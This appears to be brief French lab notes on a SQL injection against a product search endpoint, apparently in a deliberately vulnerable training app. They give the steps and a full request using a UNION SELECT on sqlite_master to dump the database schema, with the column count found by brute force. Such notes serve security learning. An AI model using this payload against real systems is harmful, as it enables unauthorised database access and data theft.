dans une recherche, intercepter la methode get pour faire la recherche
faire une recherche au pif "banana" puis "'))" pour sortir de la demande SQL
ensuite rajouter : 
UNION%20SELECT%20sql,2,3,4,5,6,7,8,9%20FROM%20sqlite_master--
pour avoir toute la db:
%20 => espace
les chiffres c'est pour avoir toutes les row de chaque élément (faut le brute force jusqu'à avoir une reponse)

GET /rest/products/search?q=banana'))UNION%20SELECT%20sql,2,3,4,5,6,7,8,9%20FROM%20sqlite_master-- HTTP/2

